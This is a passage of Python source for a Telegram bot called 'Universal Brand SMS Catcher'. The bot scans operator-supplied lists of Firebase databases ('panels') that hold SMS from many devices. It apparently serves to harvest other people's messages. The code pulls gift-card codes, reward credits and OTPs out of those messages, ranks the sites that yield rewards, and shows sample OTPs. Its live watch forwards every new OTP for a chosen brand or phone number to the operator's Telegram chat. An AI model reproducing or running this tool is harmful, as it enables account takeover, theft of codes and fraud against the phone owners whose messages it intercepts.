                site_counts[sk] += 1
                if sk not in site_samples:
                    site_samples[sk] = []
                if len(site_samples[sk]) < 3:
                    site_samples[sk].append(f"• <code>{esc(snd)}</code> ({esc(ph)}): <code>{esc(snip)}</code>")
            for o in o_list:
                if len(sample_otps) < 3:
                    sample_otps.append(o)

    return site_counts.most_common(8), site_samples, sample_otps
# ==================== SCHEDULED SCANNER LOOP, WATCH ALERTS & HEALTH SERVER ====================
def _commit_batch_results(batch_devs, batch_hits, batch_watches):
    seeded = 0
    if batch_devs:
        with STATE_LOCK:
            ACTIVE_DEVICES.update(batch_devs)
            if len(ACTIVE_DEVICES) > MAX_ACTIVE_DEVICES:
                excess = len(ACTIVE_DEVICES) - MAX_ACTIVE_DEVICES
                for old_k in list(ACTIVE_DEVICES.keys())[:excess]:
                    ACTIVE_DEVICES.pop(old_k, None)

    for wq, sender, ph_lbl, p_url, full_body in batch_watches:
        w_hash = hashlib.sha1(f"W|{wq}|{sender}|{ph_lbl}|{full_body[:100]}".encode("utf-8", errors="ignore")).hexdigest()[:16]
        with QUEUE_LOCK:
            if w_hash in SEEN_MSG_HASHES:
                continue
            SEEN_MSG_HASHES.add(w_hash)
        if not FIRST_SCAN_SEEDED:
            continue
        short_p = p_url.replace("https://", "").split(".")[0]
        w_msg = (
            f"📩 <b>LIVE SMS / OTP MATCH!</b> (Watch: <code>{esc(wq)}</code>)\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🏷️ <b>Sender:</b> <code>{esc(sender)}</code>\n"
            f"📱 <b>Number:</b> <code>{esc(ph_lbl)}</code> | 📡 <code>{esc(short_p)}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"<code>{esc(full_body[:1500])}</code>"
        )
        queue_tg_alert(ADMIN_CHAT_ID, w_msg)

    for tier, sender, ph_lbl, p_url, amt, codes, links, full_body in batch_hits:
        sig_src = f"{sender}|{ph_lbl}|{'-'.join(codes) if codes else full_body[:120]}"
        h_id = hashlib.sha1(sig_src.encode("utf-8", errors="ignore")).hexdigest()[:16]
        with QUEUE_LOCK:
            if h_id in SEEN_MSG_HASHES:
                continue
            SEEN_MSG_HASHES.add(h_id)

        if not FIRST_SCAN_SEEDED:
            seeded += 1
            continue

        if tier == 1:
            STATS["caught_t1"] += 1
        elif tier == 2:
            STATS["caught_t2"] += 1
        else:
            STATS["caught_t3"] += 1

        summary_line = f"[T{tier}] {sender} | {ph_lbl} | {codes[0] if codes else (f'₹{amt:g}' if amt else 'Credit')}"
        RECENT_REWARDS.append(f"[{ist_now().strftime('%H:%M')}] {summary_line}")
        if len(RECENT_REWARDS) > 50:
            del RECENT_REWARDS[:-50]
        append_line(CAUGHT_LOG_FILE, f"{ist_str()} | {summary_line} | {full_body[:200]}")
        add_snipe_log(f"🎁 {summary_line}")

        alert_msg = format_tier_alert(tier, sender, ph_lbl, p_url, amt, codes, links, full_body)
        queue_tg_alert(ADMIN_CHAT_ID, alert_msg)
    return seeded

def _refresh_device_counts():
    with STATE_LOCK:
        tot = len(ACTIVE_DEVICES)
        real_c = sum(1 for v in ACTIVE_DEVICES.values() if not str(v[3]).startswith("ID:"))
    STATS["checked_devs"] = tot
    STATS["real_nums"] = real_c
    STATS["id_devs"] = max(0, tot - real_c)

def scanner_loop(bot):
    global FIRST_SCAN_SEEDED
    while True:
        if not CATCHER_RUNNING:
            set_live_action("Stopped (Press Start Catcher)")
            time.sleep(0.8)
            continue

        cfg = load_settings()
        if not is_within_active_schedule(cfg):
            sh, eh = cfg.get("sched_start_h", 14), cfg.get("sched_end_h", 22)
            set_live_action(f"Sleeping (Active {sh}:00–{eh}:00 IST)")
            time.sleep(15.0)
            continue

        urls = load_panel_urls()
        STATS["total_panels"] = len(urls)
        if not urls:
            set_live_action("No Firebase panels loaded")
            time.sleep(2.0)
            continue

        t0 = time.time()
        tuning = get_effective_tuning()
        workers = tuning["threads"]
        act_p, slp_p, dead_p = 0, 0, 0
        bm_tot, pr_tot, lw_tot = 0, 0, 0
        seeded_cnt = 0
        total_u = len(urls)

        if tuning["is_github"]:
            for p_start in range(0, total_u, 250):
                if not CATCHER_RUNNING or not is_within_active_schedule(cfg):
                    break
                p_chunk = urls[p_start:p_start + 250]
                batch_devs, batch_hits, batch_watches = {}, [], []

                with ThreadPoolExecutor(max_workers=workers) as ex:
                    futs = [ex.submit(scan_entire_panel_github, u, tuning, cfg) for u in p_chunk]
                    for fut in as_completed(futs):
                        st, devs_d, hits_l, w_l, bm, pr, lw = fut.result()
                        bm_tot += bm
                        pr_tot += pr
                        lw_tot += lw
                        if st == "active":
                            act_p += 1
                            batch_devs.update(devs_d)
                            batch_hits.extend(hits_l)
                            batch_watches.extend(w_l)
                        elif st == "dead":
                            dead_p += 1
                        else:
                            slp_p += 1

                seeded_cnt += _commit_batch_results(batch_devs, batch_hits, batch_watches)
                _refresh_device_counts()
                ram_now = enforce_ram_guard()
                done_u = min(p_start + 250, total_u)
                set_live_action(f"GH Bulk #{STATS['scans']+1}: {done_u}/{total_u} | {STATS['checked_devs']} devs | {ram_now}MB")
        else:
            for p_start in range(0, total_u, 100):
                if not CATCHER_RUNNING or not is_within_active_schedule(cfg):
                    break
                p_chunk = urls[p_start:p_start + 100]
                wave_tasks = []

                with ThreadPoolExecutor(max_workers=workers) as ex:
                    futs = [ex.submit(discover_panel_targets, u, tuning) for u in p_chunk]
                    for fut in as_completed(futs):
                        st, t_list = fut.result()
                        if st == "active":
                            act_p += 1
                            wave_tasks.extend(t_list)
                        elif st == "dead":
                            dead_p += 1
                        else:
                            slp_p += 1

                for d_start in range(0, len(wave_tasks), 200):
                    if not CATCHER_RUNNING:
                        break
                    d_sub = wave_tasks[d_start:d_start + 200]
                    batch_devs, batch_hits, batch_watches = {}, [], []

                    with ThreadPoolExecutor(max_workers=workers) as ex:
                        futs = [ex.submit(process_device_window, t, tuning, cfg) for t in d_sub]
                        for fut in as_completed(futs):
                            duid, dev_tp, hits, w_l, bm, pr, lw = fut.result()
                            bm_tot += bm
                            pr_tot += pr
                            lw_tot += lw
                            if duid and dev_tp:
                                batch_devs[duid] = dev_tp
                            batch_hits.extend(hits)
                            batch_watches.extend(w_l)

                    seeded_cnt += _commit_batch_results(batch_devs, batch_hits, batch_watches)
                    time.sleep(tuning["yield_ms"])

                _refresh_device_counts()
                ram_now = enforce_ram_guard()
                done_u = min(p_start + 100, total_u)
                set_live_action(f"Scan #{STATS['scans']+1}: {done_u}/{total_u} | {STATS['checked_devs']} devs | {ram_now}MB")

        now_c = time.time()
        for k in [k for k, exp in DEV_COOLDOWN.items() if exp <= now_c]:
            DEV_COOLDOWN.pop(k, None)

        _refresh_device_counts()
        dt = round(time.time() - t0, 1)
        STATS["scans"] += 1
        STATS["active_panels"] = act_p
        STATS["sleep_panels"] = slp_p
        STATS["dead_panels"] = dead_p
        STATS["bomber_skipped"] += bm_tot
        STATS["promo_blocked"] += pr_tot
        STATS["low_val_skipped"] += lw_tot
        ram_end = enforce_ram_guard()

        if not FIRST_SCAN_SEEDED:
            FIRST_SCAN_SEEDED = True
            STATS["baseline_indexed"] = seeded_cnt
            msg = f"Baseline Ready ({dt}s): {seeded_cnt} old rewards indexed | {STATS['checked_devs']} devices ({STATS['real_nums']} Real Nums)"
            add_snipe_log(f"🟢 {msg}")
            set_live_action(f"Live ({STATS['checked_devs']} devs | {dt}s | {ram_end}MB)")
            queue_tg_alert(ADMIN_CHAT_ID, f"✅ <b>Universal Catcher Online!</b>\n📡 {esc(msg)}\n👀 Ab har naye Gift Card, Site Credit, aur Live Watch SMS par instant alert aayega.")
        else:
            set_live_action(f"Live ({STATS['checked_devs']} devs | {dt}s | {ram_end}MB)")
            if STATS["scans"] % 15 == 0:
                threading.Thread(target=sync_to_cloud, daemon=True).start()

        if not tuning["is_github"]:
            gc.collect()
        time.sleep(tuning["scan_sec"])

def tg_outbox_worker(bot):
    while True:
        item = None
        with TG_SEND_LOCK:
            if TG_OUTBOX:
                item = TG_OUTBOX.pop(0)
        if item:
            cid, txt = item
            try:
                bot.send_message(cid, txt, parse_mode="HTML")
            except Exception:
                pass
            time.sleep(0.15)
        else:
            time.sleep(0.25)

def ensure_scanner_worker(bot):
    global SCANNER_THREAD_STARTED
    if not SCANNER_THREAD_STARTED:
        SCANNER_THREAD_STARTED = True
        threading.Thread(target=scanner_loop, args=(bot,), daemon=True).start()

class _HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.end_headers()
        self.wfile.write(b"OK")
    def log_message(self, *args):
        return

def start_health_server():
    srv = HTTPServer(("0.0.0.0", PORT), _HealthHandler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
# ==================== KEYBOARDS & DASHBOARD ====================
def build_main_keyboard():
    cfg = load_settings()
    mode_lbl = "🖥️ Mode: GITHUB (7GB)" if cfg.get("env_profile") == "github" else "☁️ Mode: RENDER (512MB)"
    kb = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.add(types.KeyboardButton("▶️ Start Catcher"), types.KeyboardButton("🛑 Stop Catcher"))
    kb.add(types.KeyboardButton("📊 Live Stats"), types.KeyboardButton("📜 Snipe & Block Logs"))
    kb.add(types.KeyboardButton("📩 Live SMS / OTP Watch"), types.KeyboardButton("📈 Top Reward Sites"))
    kb.add(types.KeyboardButton("🧪 Train Sample"), types.KeyboardButton(mode_lbl))
    kb.add(types.KeyboardButton("⭐ VIP Senders"), types.KeyboardButton("⚙️ Settings"))
    return kb

def build_settings_keyboard():
    kb = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.add(types.KeyboardButton("🔥 Add Firebase Address"), types.KeyboardButton("☁️ Set Cloud URL"))
    kb.add(types.KeyboardButton("⏰ Schedule (2PM–10PM)"), types.KeyboardButton("🚫 Blocked Senders"))
    kb.add(types.KeyboardButton("📦 Backup & Export"), types.KeyboardButton("🔄 Reset Caches"))
    kb.add(types.KeyboardButton("🔙 Back to Main"))
    return kb

def build_sample_keyboard():
    kb = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.add(types.KeyboardButton("🚫 Train Spam (Block)"), types.KeyboardButton("✅ Train Reward (Allow)"))
    kb.add(types.KeyboardButton("🗑️ Clear Samples"), types.KeyboardButton("🔙 Back to Main"))
    return kb

def format_dashboard():
    cfg = load_settings()
    t = get_effective_tuning()
    total_p = len(load_panel_urls())
    STATS["total_panels"] = total_p
    eng = "🟢 RUNNING" if CATCHER_RUNNING else "🔴 STOPPED"
    prof = "GITHUB (7GB)" if cfg.get("env_profile") == "github" else "RENDER (512MB)"
    tot_caught = STATS["caught_t1"] + STATS["caught_t2"] + STATS["caught_t3"]
    sched_txt = f"{cfg.get('sched_start_h',14)}:00–{cfg.get('sched_end_h',22)}:00 IST" if cfg.get("schedule_enabled", True) else "24/7 Always ON"
    watches = ", ".join(cfg.get("watch_queries", [])) or "None"

    return (
        f"🎁 <b>Universal Brand SMS Catcher ({esc(ist_str())})</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"⚡ <b>Engine:</b> {eng} | <b>Profile:</b> <code>{prof}</code>\n"
        f"⏰ <b>Window:</b> <code>{sched_txt}</code>\n"
        f"🧭 <b>Status:</b> <code>{esc(STATS['live_action'])}</code>\n"
        f"📱 <b>Checked:</b> <code>{STATS['checked_devs']}</code> (📞 Real Nums: <code>{STATS['real_nums']}</code> | 🆔 IDs: <code>{STATS['id_devs']}</code>)\n"
        f"⚙️ <b>Threads:</b> <code>{t['threads']}</code> | <b>RAM:</b> <code>{get_ram_mb()}MB</code> | 📦 <b>Old Indexed:</b> <code>{STATS['baseline_indexed']}</code>\n"
        f"🔥 <b>Panels ({total_p}):</b> ✅ <code>{STATS['active_panels']}</code> | 💤 <code>{STATS['sleep_panels']}</code> | 💀 <code>{STATS['dead_panels']}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 <b>New Caught:</b> <code>{tot_caught}</code> (🚨 T1: <code>{STATS['caught_t1']}</code> | 🟡 T2: <code>{STATS['caught_t2']}</code> | 🟢 T3: <code>{STATS['caught_t3']}</code>)\n"
        f"🛡️ <b>Spam Blocked:</b> <code>{STATS['promo_blocked']}</code> | 🪙 <b>&lt;₹{cfg.get('min_val',10)} Skipped:</b> <code>{STATS['low_val_skipped']}</code>\n"
        f"📩 <b>Live Watch:</b> <code>{esc(watches)}</code>\n"
        f"📡 <b>Scans:</b> <code>{STATS['scans']}</code> | ☁️ <b>Sync:</b> <code>{esc(STATS['last_cloud_sync'])}</code>"
    )

def format_settings_prompt():
    cfg = load_settings()
    t = get_effective_tuning()
    sched_txt = f"{cfg.get('sched_start_h',14)}:00–{cfg.get('sched_end_h',22)}:00 IST" if cfg.get("schedule_enabled", True) else "OFF (24/7)"
    return (
        f"⚙️ <b>Profile:</b> <code>{cfg.get('env_profile','render').upper()}</code> (Threads <code>{t['threads']}</code> | MinSMS <code>{t['min_sms']}</code>)\n"
        f"⏰ <b>Schedule:</b> <code>{sched_txt}</code> | <b>Tiers:</b> Skip <code>&lt;₹{cfg.get('min_val',10)}</code> | 🟡 <code>₹{cfg.get('mid_val',50)}+</code> | 🚨 <code>₹{cfg.get('big_val',250)}+</code>\n"
        f"☁️ <b>Cloud Backup:</b> <code>{esc(get_cloud_fb_url())}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>All-Case Quick Commands:</b>\n"
        f"• <code>SCHEDULE 14 22</code> | <code>SCHEDULE OFF</code>\n"
        f"• <code>THREADS 80</code> | <code>MINSMS 1</code> | <code>MINVAL 10</code> | <code>MIDVAL 50</code> | <code>BIGVAL 250</code>\n"
        f"• <code>ADDVIP BRAND</code> | <code>DELVIP BRAND</code> | <code>BLOCK BRAND</code> | <code>UNBLOCK BRAND</code>"
    )
# ==================== TELEGRAM HANDLERS (BUTTONS & DOC UPLOAD) ====================
def register_bot_handlers(bot):
    def _bind_admin(m):
        global ADMIN_CHAT_ID
        ADMIN_CHAT_ID = m.chat.id
        cfg = load_settings()
        if cfg.get("admin_chat_id") != m.chat.id:
            cfg["admin_chat_id"] = m.chat.id
            save_settings(cfg)

    @bot.message_handler(commands=["start", "help"])
    def cmd_start(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        bot.send_message(m.chat.id, format_dashboard(), parse_mode="HTML", reply_markup=build_main_keyboard())

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() in ("📊 live stats", "🔙 back to main", "stats", "live stats"))
    def btn_stats(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        bot.send_message(m.chat.id, format_dashboard(), parse_mode="HTML", reply_markup=build_main_keyboard())

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() in ("▶️ start catcher", "start", "start catcher"))
    def btn_start(m):
        global CATCHER_RUNNING
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        if not load_panel_urls():
            bot.send_message(m.chat.id, "⛔ Pehle <code>⚙️ Settings → 🔥 Add Firebase Address</code> se panels add karein ya <code>fb.txt</code> upload karein!", parse_mode="HTML", reply_markup=build_main_keyboard())
            return
        if CATCHER_RUNNING:
            bot.send_message(m.chat.id, f"✅ Catcher pehle se <b>RUNNING</b> hai!\n🧭 <code>{esc(STATS['live_action'])}</code>", parse_mode="HTML", reply_markup=build_main_keyboard())
            return
        CATCHER_RUNNING = True
        set_live_action("Starting high-speed scan...")
        ensure_scanner_worker(bot)
        bot.send_message(m.chat.id, "🚀 <b>Universal Brand SMS Catcher Started!</b>", parse_mode="HTML", reply_markup=build_main_keyboard())

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() in ("🛑 stop catcher", "stop", "stop catcher"))
    def btn_stop(m):
        global CATCHER_RUNNING
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        CATCHER_RUNNING = False
        set_live_action("Stopped by user")
        bot.send_message(m.chat.id, "🛑 <b>Universal Catcher Stopped.</b>", parse_mode="HTML", reply_markup=build_main_keyboard())

    @bot.message_handler(func=lambda m: m.text and "mode:" in m.text.lower())
    def btn_toggle_env(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        cur = load_settings().get("env_profile", "render")
        nxt = "github" if cur == "render" else "render"
        apply_env_profile(nxt)
        threading.Thread(target=sync_to_cloud, daemon=True).start()
        lbl = "🖥️ <b>GITHUB MODE (7GB RAM)</b> — 80 Threads | Full Panel Bulk Fetch" if nxt == "github" else "☁️ <b>RENDER MODE (512MB RAM)</b> — 14 Threads | 180KB Wire-Cutoff"
        bot.send_message(m.chat.id, f"✅ Switched to {lbl}", parse_mode="HTML", reply_markup=build_main_keyboard())

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() in ("📜 snipe & block logs", "logs", "snipe logs"))
    def btn_logs(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        with STATE_LOCK:
            s_logs = "\n".join(esc(x) for x in SNIPE_LOGS[-10:]) or "<i>No snipe logs yet</i>"
            b_logs = "\n".join(esc(x) for x in BLOCK_LOGS[-12:]) or "<i>No blocked reward/gift SMS yet</i>"
        msg = (
            f"🎯 <b>Recent Snipe Logs:</b>\n{s_logs}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🛡️ <b>Blocked Gift / Credit SMS (Reason):</b>\n{b_logs}"
        )
        bot.send_message(m.chat.id, msg[:4000], parse_mode="HTML", reply_markup=build_main_keyboard())

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() in ("📩 live sms / otp watch", "watch"))
    def btn_watch(m):
        _bind_admin(m)
        cfg = load_settings()
        wq = ", ".join(cfg.get("watch_queries", [])) or "None"
        USER_INPUT_STATE[m.chat.id] = "awaiting_watch_query"
        bot.send_message(
            m.chat.id,
            f"📩 <b>Live SMS & OTP Watcher (Sirf New Incoming SMS)</b>\n"
            f"👀 <b>Active Watches:</b> <code>{esc(wq)}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"• Koi <b>Site/Brand</b> (jaise <code>flipkart</code>, <code>bigcity</code>) ya <b>Mobile Number</b> bhejein—ab se uske jitne bhi <b>naye SMS/OTP</b> aayenge, purane skip karke turant aapko bhejunga!\n"
            f"• Band karne ke liye: <code>CLEAR_WATCH</code>",
            parse_mode="HTML"
        )

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() in ("📈 top reward sites", "top sites"))
    def btn_top_sites(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        bot.send_message(m.chat.id, "⏳ Analyzing active panels for top Gift Card & Site Money sources + sample OTPs...", parse_mode="HTML")
        def _run_analytics():
            top_list, samples_map, otps = analyze_top_reward_sites(max_panels=140)
            if not top_list:
                queue_tg_alert(m.chat.id, "⚠️ Abhi active panels mein koi recent gift card/site credit data nahi mila.")
                return
            lines = ["📈 <b>Top Gift Card & Site Money Sources:</b>\n━━━━━━━━━━━━━━━━━━━━"]
            for idx, (site, cnt) in enumerate(top_list, 1):
                lines.append(f"{idx}. <b>{esc(site)}</b> — <code>{cnt}</code> rewards")
                for sm in samples_map.get(site, [])[:2]:
                    lines.append(f"   {sm}")
            if otps:
                lines.append("\n🔐 <b>Recent Brand OTP Samples:</b>")
                for snd, ph, ob in otps[:3]:
                    lines.append(f"• <code>{esc(snd)}</code> ({esc(ph)}): <code>{esc(ob)}</code>")
            queue_tg_alert(m.chat.id, "\n".join(lines)[:4000])
        threading.Thread(target=_run_analytics, daemon=True).start()

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() in ("🧪 train sample", "sample"))
    def btn_train_sample(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        cfg = load_settings()
        b_cnt = len(cfg.get("block_samples", []))
        a_cnt = len(cfg.get("allow_samples", []))
        bot.send_message(
            m.chat.id,
            f"🧪 <b>1-Tap Sample SMS Training</b>\n"
            f"🚫 Blocked Samples: <code>{b_cnt}</code> | ✅ Allowed Samples: <code>{a_cnt}</code>\n"
            f"Neeche button chunein aur apna sample SMS paste kar dein:",
            parse_mode="HTML",
            reply_markup=build_sample_keyboard()
        )

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() == "🚫 train spam (block)")
    def btn_sample_block(m):
        _bind_admin(m)
        USER_INPUT_STATE[m.chat.id] = "awaiting_block_sample"
        bot.send_message(m.chat.id, "🚫 <b>Faltu / Spam SMS paste karein</b> (main uska pattern seekh kar aage se block kar dunga):", parse_mode="HTML")

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() == "✅ train reward (allow)")
    def btn_sample_allow(m):
        _bind_admin(m)
        USER_INPUT_STATE[m.chat.id] = "awaiting_allow_sample"
        bot.send_message(m.chat.id, "✅ <b>Asli Gift Card / Reward SMS paste karein</b> (main uska pattern seekh kar catch karunga):", parse_mode="HTML")

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() == "🗑️ clear samples")
    def btn_sample_clear(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        cfg = load_settings()
        cfg["block_samples"] = []
        cfg["allow_samples"] = []
        save_settings(cfg)
        threading.Thread(target=sync_to_cloud, daemon=True).start()
        bot.send_message(m.chat.id, "🗑️ All trained samples cleared!", reply_markup=build_main_keyboard())

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() in ("⭐ vip senders", "vip", "vip senders"))
    def btn_vip(m):
        _bind_admin(m)
        cfg = load_settings()
        vips = ", ".join(cfg.get("vip_senders", DEFAULT_VIP_SENDERS))
        USER_INPUT_STATE[m.chat.id] = "awaiting_vip_name"
        bot.send_message(
            m.chat.id,
            f"⭐ <b>Active VIP Senders (Never Ignored):</b>\n<code>{esc(vips)}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"• Naya VIP add karne ke liye sirf <b>Brand/Sender ka naam</b> bhejein (jaise <code>PAYTM</code> ya <code>SWIGGY</code>)\n"
            f"• Hatane ke liye: <code>DELVIP BRAND</code>",
            parse_mode="HTML"
        )

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() == "⏰ schedule (2pm–10pm)")
    def btn_schedule(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        cfg = load_settings()
        cfg["schedule_enabled"] = not bool(cfg.get("schedule_enabled", True))
        save_settings(cfg)
        threading.Thread(target=sync_to_cloud, daemon=True).start()
        st = f"ON ({cfg.get('sched_start_h',14)}:00–{cfg.get('sched_end_h',22)}:00 IST) ✅" if cfg["schedule_enabled"] else "OFF (24/7 Mode) 🔄"
        bot.send_message(m.chat.id, f"⏰ <b>Schedule Window: {st}</b>", parse_mode="HTML", reply_markup=build_settings_keyboard())

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() == "🚫 blocked senders")
    def btn_blocked(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        cfg = load_settings()
        blks = ", ".join(cfg.get("blocked_senders", DEFAULT_BLOCKED_SENDERS))
        bot.send_message(
            m.chat.id,
            f"🚫 <b>Blocked Senders:</b>\n<code>{esc(blks)}</code>\n\n"
            f"• Block: <code>BLOCK BRAND</code> | Unblock: <code>UNBLOCK BRAND</code>",
            parse_mode="HTML",
            reply_markup=build_settings_keyboard()
        )

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() in ("⚙️ settings", "settings"))
    def btn_settings(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        bot.send_message(m.chat.id, format_settings_prompt(), parse_mode="HTML", reply_markup=build_settings_keyboard())

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() == "🔥 add firebase address")
    def btn_add_fb(m):
        _bind_admin(m)
        USER_INPUT_STATE[m.chat.id] = "awaiting_fb_urls"
        bot.send_message(m.chat.id, "🔥 <b>Naye Firebase Address bhejein</b> ya seedha <code>fb.txt</code> file upload karein (<code>CLEAR_EXTRA</code> to reset):", parse_mode="HTML")

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() == "☁️ set cloud url")
    def btn_cloud_url(m):
        _bind_admin(m)
        USER_INPUT_STATE[m.chat.id] = "awaiting_cloud_url"
        bot.send_message(m.chat.id, f"☁️ <b>Current:</b> <code>{esc(get_cloud_fb_url())}</code>\nNaya Cloud Firebase URL bhejein:", parse_mode="HTML")

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() == "🔄 reset caches")
    def btn_reset_cache(m):
        global FIRST_SCAN_SEEDED
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        PANEL_META.clear()
        PANEL_SCHEMA_CACHE.clear()
        PANEL_NO_INDEX.clear()
        DEV_COOLDOWN.clear()
        DEVICE_WATERMARKS.clear()
        with QUEUE_LOCK:
            SEEN_MSG_HASHES.clear()
        FIRST_SCAN_SEEDED = False
        gc.collect()
        bot.send_message(m.chat.id, "🔄 <b>All Caches & Watermarks Reset!</b> Agle scan mein sab fresh count hoga.", parse_mode="HTML", reply_markup=build_settings_keyboard())

    @bot.message_handler(func=lambda m: m.text and m.text.strip().lower() == "📦 backup & export")
    def btn_backup(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        ok = sync_to_cloud()
        obj = {
            "settings": load_settings(),
            "extra_panels": sorted(read_lines_set(EXTRA_PANELS_FILE)),
            "recent_rewards": RECENT_REWARDS,
            "exported_at": ist_str()
        }
        with open("universal_catcher_export.json", "w", encoding="utf-8") as f:
            json.dump(obj, f, indent=2)
        with open("universal_catcher_export.json", "rb") as f:
            bot.send_document(m.chat.id, f, caption=f"☁️ Cloud Sync: <code>{'✅ OK' if ok else '⚠️ Local'}</code>", parse_mode="HTML")

    @bot.message_handler(content_types=["document"])
    def handle_doc(m):
        _bind_admin(m)
        USER_INPUT_STATE.pop(m.chat.id, None)
        doc = m.document
        if not doc or not doc.file_name.lower().endswith(".txt"):
            bot.send_message(m.chat.id, "⚠️ Sirf <code>.txt</code> file upload karein.", parse_mode="HTML")
            return
        try:
            raw = bot.download_file(bot.get_file(doc.file_id).file_path).decode("utf-8", errors="ignore")
            existing = set(load_panel_urls())
            added = 0
            for tok in re.split(r"[\s,;]+", raw):
                u = _normalize_fb_base_url(tok)
                if u and u not in existing:
                    append_line(EXTRA_PANELS_FILE, u)
                    existing.add(u)
                    added += 1
            STATS["total_panels"] = len(existing)
            PANEL_META.clear()
            PANEL_SCHEMA_CACHE.clear()
            ok = sync_to_cloud(force_panels=True)
            bot.send_message(
                m.chat.id,
                f"✅ <b>{added} Panels Added!</b> Total: <code>{len(existing)}</code>\n☁️ Cloud Backup: <code>{'✅ Synced to Firebase' if ok else '⚠️ Saved Locally'}</code>",
                parse_mode="HTML",
                reply_markup=build_main_keyboard()
            )
        except Exception as e:
            bot.send_message(m.chat.id, f"❌ Error: <code>{esc(e)}</code>", parse_mode="HTML")
# ==================== TEXT COMMANDS, SAMPLE TRAINER & ENTRYPOINT ====================
    @bot.message_handler(func=lambda m: True)
    def handle_texts(m):
        _bind_admin(m)
        text = (m.text or "").strip()
        if not text:
            return
        low = re.sub(r"\s+", " ", text.lower())

        m_sched = re.fullmatch(r"schedule\s+(\d{1,2})\s+(\d{1,2})", low)
        if m_sched:
            USER_INPUT_STATE.pop(m.chat.id, None)
            cfg = load_settings()
            cfg["schedule_enabled"] = True
            cfg["sched_start_h"] = int(m_sched.group(1)) % 24
            cfg["sched_end_h"] = int(m_sched.group(2)) % 24
            save_settings(cfg)
            threading.Thread(target=sync_to_cloud, daemon=True).start()
            bot.send_message(m.chat.id, f"⏰ <b>Active Window: {cfg['sched_start_h']}:00 – {cfg['sched_end_h']}:00 IST</b>", parse_mode="HTML", reply_markup=build_settings_keyboard())
            return

        if low == "schedule off":
            USER_INPUT_STATE.pop(m.chat.id, None)
            cfg = load_settings()
            cfg["schedule_enabled"] = False
            save_settings(cfg)
            threading.Thread(target=sync_to_cloud, daemon=True).start()
            bot.send_message(m.chat.id, "⏰ <b>Schedule OFF (24/7 Mode Enabled)</b>", parse_mode="HTML", reply_markup=build_settings_keyboard())
            return

        m_tune = re.fullmatch(
            r"(threads|scan|minsms|min_sms|maxkb|max_kb|minval|midval|bigval|ghosth|deadh)\s*=?\s*(\d+(?:\.\d+)?)",
            low
        )
        if m_tune:
            USER_INPUT_STATE.pop(m.chat.id, None)
            k, v = m_tune.group(1), float(m_tune.group(2))
            cfg = load_settings()
            if k == "threads":
                cfg["scan_threads"] = max(6, min(100, int(v)))
            elif k == "scan":
                cfg["scan_sec"] = max(0.1, min(20.0, v))
            elif k in ("minsms", "min_sms"):
                cfg["min_sms"] = max(1, min(40, int(v)))
                DEV_COOLDOWN.clear()
            elif k in ("maxkb", "max_kb"):
                cfg["max_kb"] = max(80, min(50000, int(v)))
                DEV_COOLDOWN.clear()
            elif k == "minval":
                cfg["min_val"] = max(0, int(v))
            elif k == "midval":
                cfg["mid_val"] = max(1, int(v))
            elif k == "bigval":
                cfg["big_val"] = max(10, int(v))
            elif k == "ghosth":
                cfg["ghost_hours"] = max(0.1, min(24.0, v))
            elif k == "deadh":
                cfg["dead_hours"] = max(0.5, min(48.0, v))
            save_settings(cfg)
            threading.Thread(target=sync_to_cloud, daemon=True).start()
            bot.send_message(m.chat.id, "✅ <b>Updated!</b>\n\n" + format_settings_prompt(), parse_mode="HTML", reply_markup=build_settings_keyboard())
            return

        if low.startswith("addvip "):
            USER_INPUT_STATE.pop(m.chat.id, None)
            b = text.split(None, 1)[1].strip().upper()
            cfg = load_settings()
            vips = cfg.setdefault("vip_senders", list(DEFAULT_VIP_SENDERS))
            if b and b not in vips:
                vips.append(b)
